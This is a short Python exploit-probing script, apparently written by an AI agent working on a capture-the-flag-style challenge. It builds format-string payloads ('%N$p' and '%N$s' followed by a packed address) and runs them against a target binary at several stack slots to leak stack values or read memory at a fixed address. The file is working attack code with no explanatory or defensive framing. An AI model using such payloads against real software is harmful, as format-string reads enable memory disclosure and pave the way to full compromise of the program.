#!/usr/bin/env python3
import struct
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner import run_payload


def p64_6(x: int) -> bytes:
    return struct.pack("<Q", x)[:6]


def build(fmt: bytes, addr: int, slot: int) -> bytes:
    # Address starts on an 8-byte boundary in the stack buffer. Argument 8 maps to bytes 0..7.
    start = (slot - 8) * 8
    if len(fmt) > start:
        raise ValueError((len(fmt), start))
    return fmt + b"A" * (start - len(fmt)) + p64_6(addr)


print("=== NONCE:APPEND-ADDR-PROBE-168-CODEX-01 ===")
for slot in [20, 30, 40, 60]:
    payload = build(f"%{slot}$p.".encode(), 0x600a88, slot)
    rc, out, err = run_payload(payload)
    print(f"slot={slot} p rc={rc} out={out[:120].decode('latin-1','replace')!r}")
    if err:
        print("err", err.decode("latin-1", "replace")[:300])
    payload = build(f"%{slot}$sEND".encode(), 0x600a88, slot)
    rc, out, err = run_payload(payload)
    print(f"slot={slot} s rc={rc} raw={out[:80].hex()} text={out[:120].decode('latin-1','replace')!r}")
    if err:
        print("err", err.decode("latin-1", "replace")[:300])
